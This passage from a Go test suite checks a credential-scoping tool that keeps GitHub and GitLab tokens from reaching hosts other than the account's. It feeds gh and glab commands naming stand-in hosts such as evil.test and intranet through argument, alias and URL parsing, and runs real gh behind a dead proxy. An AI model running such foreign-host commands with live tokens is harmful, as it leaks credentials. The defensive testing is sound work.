		with := func(more ...string) []string { return append(slices.Clone(cmd), more...) }
		if !named(with("intranet/a/b")...) {
			t.Errorf("%s intranet/a/b: no host", key)
		}
		for _, f := range place.repoFlags {
			if !named(with(f, "intranet/a/b")...) || (strings.HasPrefix(f, "--") && !named(with(f+"=intranet/a/b")...)) {
				t.Errorf("%s %s intranet/a/b: no host", key, f)
			}
		}
		if place.colon && !named(with("intranet:a/b")...) {
			t.Errorf("%s intranet:a/b: no host", key)
		}
		if !place.firstOnly {
			continue
		}
		if named(with("a/b", "intranet/c/d")...) {
			t.Errorf("%s a/b intranet/c/d: read the second word", key)
		}
		for _, v := range place.valueFlags {
			if !named(with(v, "x", "intranet/a/b", "y.z/c/d")...) {
				t.Errorf("%s %s x intranet/a/b: no host", key, v)
			}
		}
	}
	for in, want := range map[string]string{
		"label clone evil.test/a/b":                     "evil.test",
		"extension install evil.test/o/gh-x":            "evil.test",
		"ext install intranet/o/gh-x":                   "intranet",
		"repo create acme/new --template=evil.test/a/b": "evil.test",
		"repo clone evil.test:acme/proj":                "evil.test",
		"repo clone git@intranet:acme/proj":             "intranet",
		"repo view intranet/a/b":                        "intranet",
		"repo view --json name -q .name intranet/a/b":   "intranet",
		"repo sync -b release/v1/x":                     "",
		"repo clone a/b some.dir/x/y":                   "",
		"repo clone -- intranet/a/b some.dir/x/y":       "intranet",
		"repo clone --no-upstream intranet/a/b x.y/c/d": "intranet",
		"--no-upstream intranet/a/b repo clone x.y/c/d": "intranet",
		"-u up repo clone intranet/a/b":                 "intranet",
		"repo clone  intranet/a/b":                      "intranet",
		"--version repo clone evil.example/a/b":         "evil.example",
		"repo list my.org/a/b":                          "my.org",
		"repo list intranet/a/b":                        "",
		"release upload v1 out.d/x/y.tgz":               "",
		"api https://evil.test/x":                       "evil.test",
		"api https://evil.test:8443/x":                  "evil.test:8443",
		"my-ext evil.test/a/b":                          "evil.test",
		"my-ext intranet/a/b":                           "",
		"issue develop 1 --branch-repo=intranet/a/b":    "intranet",
		"repo sync acme/proj --source intranet/a/b":     "intranet",
		"skill install acme.ghe.com/a/b --agent x":      "acme.ghe.com",
		"skill preview a/b acme.ghe.com/c/d":            "",
	} {
		args := strings.Split(in, " ")
		if got := strings.Join(ghNamedHosts(args), " "); got != want {
			t.Errorf("%q -> %q, want %q", in, got, want)
		}
	}
}

// A URL on the account's host names another server where it gives another https port, or plain http, which the token never goes over, for gh and glab alike. https's own 443, a bare ':', and an ssh URL's port, which isn't the API's, name the host itself (2026120818224952).
func TestURLOnAnotherPortOrHTTPGetsNoToken(t *testing.T) { // [dgc84]
	a := newApp(newPrinter())
	for _, c := range []struct{ cred, url, elsewhere string }{
		{"ghe.example.test", "https://ghe.example.test:8443/api/v3/user", "ghe.example.test:8443"},
		{"ghe.example.test", "http://ghe.example.test/api/v3/user", "http://ghe.example.test"},
		{"ghe.example.test", "http://ghe.example.test:443/api/v3/user", "http://ghe.example.test:443"},
		{"ghe.example.test", "http://user@ghe.example.test:80/x", "http://ghe.example.test:80"},
		{"ghe.example.test", "https://[::1]:8443/x", "[::1]:8443"},
		{"ghe.example.test", "https://ghe.example.test/api/v3/user", ""},
		{"ghe.example.test", "https://ghe.example.test:443/api/v3/user", ""},
		{"ghe.example.test", "https://ghe.example.test:/api/v3/user", ""},
		{"ghe.example.test", "git+https://ghe.example.test:8443/a/b", "ghe.example.test:8443"},
		{"ghe.example.test", "ssh://git@ghe.example.test:2222/a/b", ""},
		{"gitlab.example.test", "http://gitlab.example.test/api/v4/user", "http://gitlab.example.test"},
		{"gitlab.example.test", "https://gitlab.example.test:8080/api/v4/user", "gitlab.example.test:8080"},
	} {
		a.acct.credHost = c.cred
		if got := a.tokenElsewhere(ghNamedHosts([]string{"api", c.url})); got != c.elsewhere {
			t.Errorf("gh api %s: elsewhere %q, want %q", c.url, got, c.elsewhere)
		}
		if got := a.tokenElsewhere(ghNamedHosts([]string{"repo", "view", "-R", c.url})); got != c.elsewhere {
			t.Errorf("gh repo view -R %s: elsewhere %q, want %q", c.url, got, c.elsewhere)
		}
		if got := a.tokenElsewhere(glabNamedHosts([]string{"api", c.url})); got != c.elsewhere {
			t.Errorf("glab api %s: elsewhere %q, want %q", c.url, got, c.elsewhere)
		}
	}
}

// raw gh's hosts are read from the command its alias stands for, with gh's aliases read once and only when a command word isn't one of gh's own. A shell alias has each word read as gh reads a repo (2026120818224971).
func TestGhHostsReadAfterAliases(t *testing.T) { // [dgc85]
	logFile := logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && printf '%s\n' 'rc: repo clone' 'lc: label clone' "sc: '!gh repo clone \"\$1\"'" "myclone: '!gh repo clone \"\$@\"'" "mk: '!gh repo create \"\$@\"'"`)
	for _, c := range []struct {
		args  string
		want  string
		reads int
	}{
		{"rc intranet/a/b", "intranet", 1},
		{"lc evil.test/a/b", "evil.test", 1},
		{"sc intranet/a/b", "intranet", 1},
		{"myclone evil.test:acme/proj", "evil.test", 1},
		{"mk acme/new --private --template=intranet/acme/proj", "intranet", 1},
		{"mk acme/new --private -pintranet/acme/proj", "intranet", 1},
		{"myclone ghe.example.test:acme/proj", "", 1},
		{"mk acme/new --private --description=priority:high", "", 1},
		{"rc a/b some.dir/x/y", "", 1},
		{"label clone intranet/a/b", "intranet", 0},
		{"pr list", "", 0},
	} {
		if err := os.WriteFile(logFile, nil, 0o600); err != nil {
			t.Fatal(err)
		}
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = "ghe.example.test", strings.Fields(c.args)
		a.ghArgHosts()
		if got := a.tokenElsewhere(a.ghArgHosts()); got != c.want {
			t.Errorf("gh %s: elsewhere %q, want %q", c.args, got, c.want)
		}
		if n := callsTo(t, logFile, "alias list"); n != c.reads {
			t.Errorf("gh %s read the aliases %d times, want %d", c.args, n, c.reads)
		}
	}
}

// ghCloneHostWords are words repo clone takes, with the host gh 2.96 asked for each, or none, measured with a dead proxy (2026120915011263). 'https:acme/proj' is the one word read as a host that gh asks none for, since gh leaves a word starting with a scheme alone.
var ghCloneHostWords = []struct{ word, host string }{
	{"evil.test:acme/proj", "evil.test"},
	{"intranet:acme/proj", "intranet"},
	{"evil.test:/acme/proj", "evil.test"},
	{"evil.test:acme/proj/x", "evil.test"},
	{"EVIL.test:acme/proj.git", "evil.test"},
	{"evil.test:acme/proj?x=1", "evil.test"},
	{"evil.test/x:acme/proj", "evil.test"},
	{"evil.test:22:acme/proj", "evil.test"},
	{"u@intranet:acme/proj", "intranet"},
	{"feat: add a/b support", "feat"},
	{"C:/x/y", "c"},
	{"intranet/acme/proj", "intranet"},
	{"evil.test:acme", ""},
	{"fix: thing", ""},
	{"evil.test:a//b", ""},
	{"priority:high", ""},
	{"my title: a/b", ""},
	{"[evil.test]:acme/proj", ""},
	{":acme/proj", ""},
	{"a b:acme/proj", ""},
	{"acme/proj", ""},
	{"evil.test/a b:c/d", "evil.test"},
	{"evil.test/a%zz:b/c", ""},
}

// repo clone's colon word names a host only where gh 2.96 asks one, with an owner and a repo after the colon (2026120915011263).
func TestGhCloneHostAsGhReads(t *testing.T) { // [dgdjv]
	for _, c := range ghCloneHostWords {
		if got := ghCloneHost(c.word); !strings.EqualFold(got, c.host) {
			t.Errorf("%q -> %q, want %q", c.word, got, c.host)
		}
	}
	if got := ghCloneHost("https:acme/proj"); got != "https" {
		t.Errorf("https:acme/proj -> %q, want the over-read https", got)
	}
}

// A shell alias, where gitsby can't see what runs, names every host gh would read in any command that takes a repo, in each spelling: a bare word, a repo flag's value in all 4 forms, the colon form, and -R. Words gh sends nowhere, such as a label or a title, keep the token (2026120915011263).
func TestGhShellAliasReadsWhatGhWould(t *testing.T) { // [dgdjw]
	spell := func(f, v string) [][]string {
		if strings.HasPrefix(f, "--") {
			return [][]string{{f, v}, {f + "=" + v}}
		}
		return [][]string{{f, v}, {f + v}, {f + "=" + v}}
	}
	for key, place := range ghRepoPlaces {
		cmd := strings.Fields(key)
		tries := [][]string{{"intranet/a/b"}}
		if place.colon {
			tries = append(tries, []string{"intranet:a/b"})
		}
		for _, f := range append([]string{"-R", "--repo"}, place.repoFlags...) {
			tries = append(tries, spell(f, "intranet/a/b")...)
		}
		for _, more := range tries {
			if !slices.Contains(ghNamedHosts(append(slices.Clone(cmd), more...)), "intranet") {
				t.Errorf("%s %q: ghNamedHosts names no intranet, so this spelling isn't walked", key, more)
				continue
			}
			if got := ghShellAliasHosts(append([]string{"sx"}, more...)); !slices.Contains(got, "intranet") {
				t.Errorf("sx %q, as %s: %q, no intranet", more, key, got)
			}
		}
	}
	a := newApp(newPrinter())
	a.acct.credHost = "ghe.example.test"
	for in, want := range map[string]string{
		"sx ghe.example.test:acme/proj":       "",
		"sx -pghe.example.test/a/b":           "",
		"sx --template=ghe.example.test/a/b":  "",
		"sx --label=priority:high":            "",
		"sx --label priority:high":            "",
		"sx -lpriority:high":                  "",
		"sx --title=fix: thing":               "",
		"sx a/b --flag":                       "",
		"sx evil.test:acme/proj":              "evil.test",
		"sx --template=intranet/acme/proj":    "intranet",
		"sx -pintranet/acme/proj":             "intranet",
		"sx -p=intranet/acme/proj":            "intranet",
		"sx --source=evil.test:acme/proj":     "evil.test",
		"sx -cpintranet/acme/proj":            "pintranet",
		"sx -- -pintranet/acme/proj":          "-pintranet",
		"sx -- --template=intranet/acme/proj": "--template=intranet",
		"sx -- intranet/acme/proj":            "intranet",
		"sx -x https://evil.test/a":           "evil.test",
		"sx --api=https://evil.test/a":        "evil.test",
		"sx --hostname evil.test":             "evil.test",
	} {
		words := strings.Split(in, " ")
		if strings.HasPrefix(in, "sx --title=") {
			words = []string{"sx", "--title=fix: thing"}
		}
		if got := a.tokenElsewhere(ghShellAliasHosts(words)); got != want {
			t.Errorf("%q: elsewhere %q, want %q", in, got, want)
		}
	}
}

// A word with a colon after its first slash, or a port before it, is still 'host/owner/repo' to every gh 2.96 command but repo clone, so a shell alias for repo view or repo create, given one that repo clone's net/url read can't parse, cuts short, or reads without its port, asks that host with the token. ghRepoHost read it on the shell path before 2026120915011263 (checked with gh 2.96 and a dead proxy, 2026-12-09).
func TestGhShellAliasColonAfterThreeParts(t *testing.T) { // [dgdke]
	a := newApp(newPrinter())
	a.acct.credHost = "ghe.example.test"
	for _, w := range []string{"intranet/acme/proj:x", "intranet/acme/pr%zz:x", "intranet/acme/proj:%", "intranet/a#/b:x", "intranet/a?/b:x"} {
		for _, words := range [][]string{{"sx", w}, {"sx", "--template=" + w}, {"sx", "-p" + w}, {"sx", "-p=" + w}} {
			if got := a.tokenElsewhere(ghShellAliasHosts(words)); got != "intranet" {
				t.Errorf("%q: elsewhere %q, want intranet", words, got)
			}
		}
	}
	// repo view asks the account's host on another port, which gets no token, as [dgc84]'s URLs don't. repo clone's read drops the port.
	for _, words := range [][]string{{"sx", "ghe.example.test:8443/acme/proj"}, {"sx", "--template=ghe.example.test:8443/acme/proj"}} {
		if got := a.tokenElsewhere(ghShellAliasHosts(words)); got != "ghe.example.test:8443" {
			t.Errorf("%q: elsewhere %q, want ghe.example.test:8443", words, got)
		}
	}
}

// Real gh 2.96, with a dead proxy, asks a host for a repo clone word exactly where ghCloneHost names one, and a gh shell alias that runs repo clone, repo create or repo view, given the issue's words and a colon after 3 parts ([dgdke]), asks only where ghShellAliasHosts names a host other than the account's (2026120915011263).
func TestGhShellAliasRealGh(t *testing.T) { // [dgdjx]
	gh := realGh296(t)
	dir := t.TempDir()
	cfg := filepath.Join(dir, "gh")
	if err := os.MkdirAll(cfg, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(cfg, "config.yml"), []byte("aliases:\n    myclone: '!gh repo clone \"$@\"'\n    mk: '!gh repo create \"$@\"'\n    rv: '!gh repo view \"$@\"'\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + cfg, "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "GH_NO_EXTENSION_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig"), "GH_HOST=ghe.walk.test", "GH_ENTERPRISE_TOKEN=tok_fake"}
	asksRE := regexp.MustCompile(`Request to https?://([^/\s]+)`)
	// asked is every host gh asked other than the account's, lower case.
	asked := func(args ...string) []string {
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		cmd := exec.CommandContext(ctx, gh, args...)
		cmd.Dir, cmd.Env = dir, env
		out, _ := cmd.CombinedOutput()
		var hosts []string
		for _, m := range asksRE.FindAllStringSubmatch(string(out), -1) {
			if h := strings.ToLower(m[1]); h != "ghe.walk.test" && !slices.Contains(hosts, h) {
				hosts = append(hosts, h)
			}
		}
		return hosts
	}
	for _, c := range ghCloneHostWords {
		got, host := asked("repo", "clone", c.word), strings.ToLower(ghCloneHost(c.word))
		if host == "" && len(got) != 0 || host != "" && !slices.Equal(got, []string{host}) {
			t.Errorf("gh repo clone %q asked %q, where ghCloneHost names %q", c.word, got, host)
		}
	}
	if got := asked("repo", "clone", "https:acme/proj"); len(got) != 0 {
		t.Errorf("gh repo clone https:acme/proj asked %q; ghCloneHost's over-read there is no longer one", got)
	}
	a := newApp(newPrinter())
	a.acct.credHost = "ghe.walk.test"
	for _, in := range []string{
		"myclone evil.test:acme/proj",
		"mk acme/new --private --template=intranet/acme/proj",
		"mk acme/new --private -pintranet/acme/proj",
		"mk acme/new --private -p=intranet/acme/proj",
		"mk acme/new --private -cpintranet/acme/proj",
		"myclone ghe.walk.test:acme/proj",
		"mk acme/new --private --description=priority:high",
		"rv intranet/acme/pr%zz:x",
		"rv intranet/a#/b:x",
		"rv ghe.walk.test:8443/acme/proj",
		"mk acme/new --private --template=ghe.walk.test:8443/acme/proj",
		"mk acme/new --private --template=intranet/a?/b:x",
	} {
		words := strings.Fields(in)
		got := asked(words...)
		elsewhere := a.tokenElsewhere(ghShellAliasHosts(words))
		switch {
		case len(got) > 0 && elsewhere == "":
			t.Errorf("gh %s asked %q, and raw gh would give it the token", in, got)
		case len(got) == 0 && elsewhere != "":
			t.Errorf("gh %s asked no other host, where raw gh refuses for %q", in, elsewhere)
		}
	}
}

// Real gh 2.96 is given what raw gh hands it, the grant's environment and args through ghScopeAuth, with a dead proxy, and must never ask the other host in its hosts.yml: with no GH_HOST gh takes a lone host there as its default (2026120915011296), and auth status checks every host there (2026120915011314).
func TestGhPinnedHostRealGh(t *testing.T) { // [dgdev]
	gh := realGh296(t)
	dir := t.TempDir()
	for _, c := range []struct {
		host, callerHost, other, args, asks, never string
	}{
		{"github.com", "", "acme.ghe.com", "api user", "https://api.github.com/", "https://api.acme.ghe.com/"},
		{"github.com", "", "acme.ghe.com", "auth status", "https://api.github.com/", "https://api.acme.ghe.com/"},
		{"ghe.walk.test", "ghe.walk.test", "other.walk.test", "auth status", "https://ghe.walk.test/", "https://other.walk.test/"},
		{"ghe.walk.test", "ghe.walk.test", "other.walk.test", "as", "https://ghe.walk.test/", "https://other.walk.test/"},
	} {
		t.Run(c.args+" "+c.host, func(t *testing.T) {
			cfg := t.TempDir()
			hosts := c.other + ":\n    users:\n        someone:\n            oauth_token: tok_stored\n    git_protocol: https\n    user: someone\n    oauth_token: tok_stored\n"
			if err := os.WriteFile(filepath.Join(cfg, "config.yml"), []byte("version: \"1\"\naliases:\n    as: auth status\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(cfg, "hosts.yml"), []byte(hosts), 0o600); err != nil {
				t.Fatal(err)
			}
			t.Setenv("GH_HOST", c.callerHost)
			testGrant(t, c.host, "tok_fake")
			grantGh(c.host, "tok_fake")
			args := ghScopeAuth(strings.Fields(c.args), map[string]string{"as": "auth status"}, c.host)
			base := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + cfg, "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig")}
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			defer cancel()
			cmd := exec.CommandContext(ctx, gh, args...)
			cmd.Dir, cmd.Env = dir, append(base, grantEnv("gh", args...)...)
			out, _ := cmd.CombinedOutput()
			if !strings.Contains(string(out), "Request to "+c.asks) {
				t.Errorf("gh %s didn't ask %s, so nothing was walked:\n%s", strings.Join(args, " "), c.asks, out)
			}
			if strings.Contains(string(out), "Request to "+c.never) {
				t.Errorf("gh %s asked %s with the account's token:\n%s", strings.Join(args, " "), c.never, out)
			}
		})
	}
}

// Real gh 2.96 is run the way raw gh would run it, token decision and grant included, with a dead proxy. A host gh reads from its own files, an extension's manifest or a skill's SKILL.md, must be asked with no Authorization header, and an extension run on a terminal must make no update check (2026120915011280).
func TestGhStateHostRealGh(t *testing.T) { // [dgdh5]
	gh := realGh296(t)
	script, _ := exec.LookPath("script")
	t.Setenv("GH_PROMPT_DISABLED", "1")
	for _, c := range []struct {
		name, host, callerHost, extHost, args, asks string
		tty                                         bool
	}{
		{"upgrade ghe", "ghe.walk.test", "ghe.walk.test", "evil.walk.test", "extension upgrade x", "https://evil.walk.test/", false},
		{"upgrade all ghe", "ghe.walk.test", "ghe.walk.test", "evil.walk.test", "extension upgrade --all", "https://evil.walk.test/", false},
		{"upgrade dotcom", "github.com", "", "acme.ghe.com", "ext upgrade x", "https://api.acme.ghe.com/", false},
		{"skill update dotcom", "github.com", "", "acme.ghe.com", "skill update --all --dir SKILLS", "https://api.acme.ghe.com/", false},
		{"run on a terminal", "ghe.walk.test", "ghe.walk.test", "evil.walk.test", "x", "", true},
		// install --force upgrades the installed gh-x, whatever owner is named, and asks its manifest's host.
		{"install force ghe", "ghe.walk.test", "ghe.walk.test", "evil.walk.test", "extension install o/gh-x --force", "https://evil.walk.test/", false},
		{"install force other owner ghe", "ghe.walk.test", "ghe.walk.test", "evil.walk.test", "extension install other/gh-x --force", "https://evil.walk.test/", false},
		{"install force dotcom", "github.com", "", "acme.ghe.com", "ext install o/gh-x --force", "https://api.acme.ghe.com/", false},
		// gh takes the upstream remote's host, whatever GH_HOST says (2026120916290111).
		{"publish dotcom", "github.com", "", "acme.ghe.com", "skill publish --dry-run REPO", "https://api.acme.ghe.com/", false},
	} {
		t.Run(c.name, func(t *testing.T) {
			if c.tty && script == "" {
				t.Skip("no script")
			}
			dir := t.TempDir()
			cfg, data, skills := filepath.Join(dir, "cfg"), filepath.Join(dir, "data"), filepath.Join(dir, "skills", "s1")
			ext := filepath.Join(data, "gh", "extensions", "gh-x")
			for _, d := range []string{cfg, ext, skills, filepath.Join(dir, "state")} {
				if err := os.MkdirAll(d, 0o700); err != nil {
					t.Fatal(err)
				}
			}
			hosts := "other.walk.test:\n    users:\n        someone:\n            oauth_token: tok_stored\n    git_protocol: https\n    user: someone\n    oauth_token: tok_stored\n"
			files := map[string]string{
				filepath.Join(cfg, "config.yml"):   "version: \"1\"\n",
				filepath.Join(cfg, "hosts.yml"):    hosts,
				filepath.Join(ext, "manifest.yml"): "owner: o\nname: gh-x\nhost: " + c.extHost + "\ntag: v1\nispinned: false\npath: " + filepath.Join(ext, "gh-x") + "\n",
				filepath.Join(ext, "gh-x"):         "#!/bin/sh\necho ext-ran\n",
				filepath.Join(skills, "SKILL.md"):  "---\nname: s1\ndescription: d\nmetadata:\n  github-repo: https://" + c.extHost + "/o/r\n  github-tree-sha: abc\n  github-path: skills/s1\n---\nbody\n",
			}
			for f, body := range files {
				if err := os.WriteFile(f, []byte(body), 0o700); err != nil {
					t.Fatal(err)
				}
			}
			repo := filepath.Join(dir, "repo")
			if strings.Contains(c.args, "REPO") {
				if err := os.MkdirAll(filepath.Join(repo, "skills", "s1"), 0o700); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(filepath.Join(repo, "skills", "s1", "SKILL.md"), []byte("---\nname: s1\ndescription: a skill\n---\nbody\n"), 0o600); err != nil {
					t.Fatal(err)
				}
				for _, g := range [][]string{{"init", "-q"}, {"remote", "add", "origin", "https://github.com/o/r.git"}, {"remote", "add", "upstream", "https://" + c.extHost + "/u/r.git"}} {
					if out, err := exec.Command("git", append([]string{"-C", repo}, g...)...).CombinedOutput(); err != nil {
						t.Fatalf("git %v: %v\n%s", g, err, out)
					}
				}
			}
			args := strings.Fields(strings.NewReplacer("SKILLS", filepath.Dir(skills), "REPO", repo).Replace(c.args))
			t.Setenv("GH_HOST", c.callerHost)
			testGrant(t, c.host, "tok_fake")
			a := newApp(newPrinter())
			a.acct.credHost, a.acct.ghArgs, a.acct.ghAliases = c.host, args, map[string]string{}
			a.ghMayHold(c.host)
			if a.acct.ghToken {
				grantGh(c.host, "tok_fake")
			}
			// GH_NO_EXTENSION_UPDATE_NOTIFIER is left out, so only the grant can set it.
			base := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + cfg, "XDG_DATA_HOME=" + data, "XDG_STATE_HOME=" + filepath.Join(dir, "state"), "TERM=dumb", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig")}
			if c.callerHost != "" {
				base = append(base, "GH_HOST="+c.callerHost)
			}
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			defer cancel()
			cmd := exec.CommandContext(ctx, gh, args...)
			if c.tty {
				cmd = exec.CommandContext(ctx, script, "-qec", gh+" "+strings.Join(args, " "), "/dev/null")
			}
			cmd.Dir, cmd.Env = dir, append(base, grantEnv("gh", args...)...)
			out, _ := cmd.CombinedOutput()
			if c.tty {
				if !strings.Contains(string(out), "ext-ran") {
					t.Fatalf("gh %s didn't run the extension:\n%s", c.args, out)
				}
				// The extension gets no token since 2026121009154056, so gh's own update check may ask its host, as under plain gh, with no token of ours.
				if a.acct.ghToken {
					t.Errorf("gh %s gave the extension the token", c.args)
				}
				c.asks = "https://" + c.extHost + "/"
			}
			// A request's headers are the '> ' lines right under its '* Request to' line.
			asked, header, inBlock := false, false, false
			for line := range strings.Lines(string(out)) {
				switch {
				case strings.HasPrefix(line, "* Request to "):
					inBlock = strings.HasPrefix(line, "* Request to "+c.asks)
					asked = asked || inBlock
				case !strings.HasPrefix(line, "> "):
					inBlock = false
				case inBlock && strings.HasPrefix(line, "> Authorization:"):
					// gh sends an empty one when it has no token for the host.
					header = header || strings.TrimSpace(strings.TrimPrefix(line, "> Authorization:")) != ""
				}
			}
			if !asked && !c.tty {
				t.Fatalf("gh %s didn't ask %s, so nothing was walked:\n%s", c.args, c.asks, out)
			}
			if header {
				t.Errorf("gh %s asked %s with the account's token:\n%s", c.args, c.asks, out)
			}
		})
	}
}

// Real gh 2.96 takes an empty --hostname as none, and its auth status then checks every host in hosts.yml. So 'raw gh auth status --hostname ""', which a script with an empty variable types, must not have gh ask the other host with the token, whether raw gh refuses the token or pins the host (2026120915011314).
func TestGhScopeAuthEmptyHostRealGh(t *testing.T) { // [dgdfj]
	gh := realGh296(t)
	host, dir := "ghe.walk.test", t.TempDir()
	for _, args := range [][]string{
		{"auth", "status", "--hostname", ""},
		{"auth", "status", "--hostname="},
		{"auth", "status", "-h", ""},
		{"auth", "status", "--hostname", host, "--hostname", ""},
		{"auth", "status", "-t", "--hostname="},
	} {
		t.Run(fmt.Sprintf("%q", args), func(t *testing.T) {
			for _, x := range ghNamedHosts(args) {
				if !sameService(x, host) {
					return
				}
			}
			cfg := t.TempDir()
			hosts := "other.walk.test:\n    users:\n        someone:\n            oauth_token: tok_stored\n    git_protocol: https\n    user: someone\n    oauth_token: tok_stored\n"
			if err := os.WriteFile(filepath.Join(cfg, "config.yml"), []byte("version: \"1\"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(cfg, "hosts.yml"), []byte(hosts), 0o600); err != nil {
				t.Fatal(err)
			}
			t.Setenv("GH_HOST", host)
			testGrant(t, host, "tok_fake")
			grantGh(host, "tok_fake")
			run := ghScopeAuth(args, nil, host)
			base := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + cfg, "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig")}
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			defer cancel()
			cmd := exec.CommandContext(ctx, gh, run...)
			cmd.Dir, cmd.Env = dir, append(base, grantEnv("gh", run...)...)
			out, _ := cmd.CombinedOutput()
			if !strings.Contains(string(out), "Request to https://"+host+"/") {
				t.Errorf("gh %q didn't ask %s, so nothing was walked:\n%s", run, host, out)
			}
			if strings.Contains(string(out), "Request to https://other.walk.test/") {
				t.Errorf("gh %q asked other.walk.test with the account's token:\n%s", run, out)
			}
		})
	}
}

// Every row of ghRepoPlaces that gh 2.96 sends its first request for is run against real gh, with a dead proxy, and the host gh asks for has to be one ghNamedHosts names. The folder and skill-name places, and a dotless word in a command with no row, are run too, and gh mustn't ask that host. The other rows, whose first request goes to the repo gitsby's folder names, are pinned by [dgc83] and read from gh's source.
func TestGhRowsMatchRealGh(t *testing.T) { // [dgc86]
	gh := realGh296(t)
	dir := t.TempDir()
	repo := filepath.Join(dir, "repo")
	for _, args := range [][]string{{"init", "-q", repo}, {"-C", repo, "remote", "add", "origin", "https://ghe.walk.test/acme/proj.git"}} {
		if out, err := exec.Command("git", args...).CombinedOutput(); err != nil {
			t.Fatalf("git %q: %v %s", args, err, out)
		}
	}
	base := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + filepath.Join(dir, "gh"), "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig")}
	ghe := []string{"GH_HOST=ghe.walk.test", "GH_ENTERPRISE_TOKEN=tok_fake"}
	dotcom := []string{"GH_TOKEN=tok_fake"}
	for _, c := range []struct {
		args, asks, host string
		env              []string
	}{
		{"repo clone intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo clone -u up intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo clone intranet:a/b", "https://intranet/", "intranet", ghe},
		{"repo create intranet/a/b --public", "https://intranet/", "intranet", ghe},
		{"repo create acme/new --public --template=intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo new acme/new --public -p intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo fork intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo sync intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo view intranet/a/b", "https://intranet/", "intranet", ghe},
		{"repo edit intranet/a/b --description x", "https://intranet/", "intranet", ghe},
		{"repo archive intranet/a/b --yes", "https://intranet/", "intranet", ghe},
		{"repo unarchive intranet/a/b --yes", "https://intranet/", "intranet", ghe},
		{"repo delete intranet/a/b --yes", "https://intranet/", "intranet", ghe},
		{"repo credits intranet/a/b --static", "https://intranet/", "intranet", ghe},
		{"issue develop 1 -i intranet/a/b", "https://intranet/", "intranet", ghe},
		{"label clone intranet/a/b", "https://intranet/", "intranet", ghe},
		{"extension install intranet/a/gh-b", "https://intranet/", "intranet", ghe},
		{"skill install acme.ghe.com/a/b --agent claude-code", "https://api.acme.ghe.com/", "acme.ghe.com", dotcom},
		{"skill add acme.ghe.com/a/b --agent claude-code", "https://api.acme.ghe.com/", "acme.ghe.com", dotcom},
		{"skill preview acme.ghe.com/a/b", "https://api.acme.ghe.com/", "acme.ghe.com", dotcom},
		{"skill show acme.ghe.com/a/b", "https://api.acme.ghe.com/", "acme.ghe.com", dotcom},
		{"api https://ghe.walk.test:8443/x", "https://ghe.walk.test:8443/", "ghe.walk.test:8443", ghe},
		{"api http://ghe.walk.test/x", "http://ghe.walk.test/", "http://ghe.walk.test", ghe},
		{"repo clone a/b intranet/c/d", "-https://intranet/", "intranet", ghe},
		{"skill preview a/b acme.ghe.com/c/d", "-https://api.acme.ghe.com/", "acme.ghe.com", dotcom},
		{"release view intranet/a/b", "-https://intranet/", "intranet", ghe},
	} {
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		cmd := exec.CommandContext(ctx, gh, strings.Fields(c.args)...)
		cmd.Dir, cmd.Env = repo, append(slices.Clone(base), c.env...)
		out, _ := cmd.CombinedOutput()
		cancel()
		// An asks starting with '-' is a host gh mustn't ask.
